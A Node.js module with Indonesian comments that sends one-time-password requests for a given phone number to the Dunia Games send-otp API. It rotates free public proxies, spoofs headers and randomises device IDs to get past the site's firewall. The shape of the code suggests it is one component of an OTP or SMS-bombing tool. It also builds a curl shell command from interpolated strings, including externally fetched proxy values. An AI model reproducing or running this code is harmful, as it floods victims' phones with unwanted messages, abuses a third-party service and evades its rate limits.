const { exec } = require('child_process');
const crypto = require('crypto');

// Fungsi untuk mengambil daftar proxy dari API Proxyscrape
async function getFreeProxies() {
    try {
        const res = await fetch('https://api.proxyscrape.com/v4/free-proxy-list/get?request=display_proxies&proxy_format=ipport&format=json', {
            headers: { 'User-Agent': 'Mozilla/5.0' }
        });
        const data = await res.json();
        
        if (!data.proxies || data.proxies.length === 0) return [];
        
        // Ubah format JSON menjadi array string "http://ip:port"
        return data.proxies.map(p => `http://${p.ip}:${p.port}`);
    } catch (error) {
        console.error("[-] Gagal mengambil daftar proxy:", error.message);
        return [];
    }
}

async function sendDuniaGames(mobile) {
    let cleanPhone = mobile.replace(/\D/g, '');
    if (cleanPhone.startsWith('0')) cleanPhone = cleanPhone.substring(1);
    else if (cleanPhone.startsWith('62')) cleanPhone = cleanPhone.substring(2);
    
    const phonePlus = `+62${cleanPhone}`;
    const phone62 = `62${cleanPhone}`;
    const deviceId = crypto.randomUUID();
    const payload = `{"phoneNumber":"${phonePlus}","userName":"${phone62}"}`;

    // Ambil daftar proxy terbaru
    console.log("[*] Mengambil daftar proxy terbaru...");
    let proxies = await getFreeProxies();
    
    if (proxies.length === 0) {
        console.log("[!] Proxy kosong, mencoba tanpa proxy (Direct)...");
        proxies = [null]; // Null berarti tembak langsung (Direct)
    } else {
        // Acak urutan proxy
        proxies = proxies.sort(() => Math.random() - 0.5);
        console.log(`[+] Mendapatkan ${proxies.length} proxy. Siap mencoba.`);
    }

    const maxRetries = 3; // Maksimal coba 3 proxy berbeda
    for (let attempt = 1; attempt <= maxRetries; attempt++) {
        const proxy = proxies[attempt - 1];
        
        let proxyArgs = "";
        if (proxy) {
            proxyArgs = `-x "${proxy}" --max-time 10`;
            console.log(`[~] Percobaan ${attempt}/${maxRetries}: Menggunakan proxy ${proxy}`);
        } else {
            proxyArgs = `--max-time 10`;
            console.log(`[~] Percobaan ${attempt}/${maxRetries}: Tanpa proxy (Direct)`);
        }

        const curlCmd = `curl -s ${proxyArgs} -X POST 'https://api.duniagames.co.id/api/user/api/v2/user/send-otp' \
        -H 'Content-Type: application/json' \
        -H 'Origin: https://duniagames.co.id' \
        -H 'Referer: https://duniagames.co.id/' \
        -H 'x-device: ${deviceId}' \
        --data-raw '${payload}'`;

        const result = await new Promise((resolve) => {
            // Timeout eksekusi 12 detik (beri waktu curl untuk connect via proxy)
            exec(curlCmd, { timeout: 12000 }, (error, stdout, stderr) => {
                if (error) {
                    return resolve({ success: false, message: 'cURL / Proxy Error', raw: stderr || error.message });
                }
                try {
                    const parsed = JSON.parse(stdout);
                    if (parsed.code === 0 || String(parsed.message).toLowerCase().includes('success')) {
                        return resolve({ success: true, message: 'OTP Sent Successfully', raw: parsed });
                    }
                    return resolve({ success: false, message: 'Rejected by server', raw: parsed });
                } catch (e) {
                    return resolve({ success: false, message: 'Blocked by WAF (HTML)', raw: stdout.substring(0, 50) });
                }
            });
        });

        if (result.success) {
            console.log(`[+] Sukses via proxy ${proxy || 'Direct'}!`);
            return { success: true, provider: 'duniagames', message: result.message, raw: result.raw };
        } else {
            console.log(`[-] Gagal: ${result.message} (${result.raw})`);
            // Lanjut ke loop berikutnya untuk mencoba proxy lain
        }
    }

    // Jika 3 percobaan semuanya gagal
    return { success: false, provider: 'duniagames', message: 'Semua percobaan proxy gagal', raw: 'Max retries reached' };
}

module.exports = { sendDuniaGames };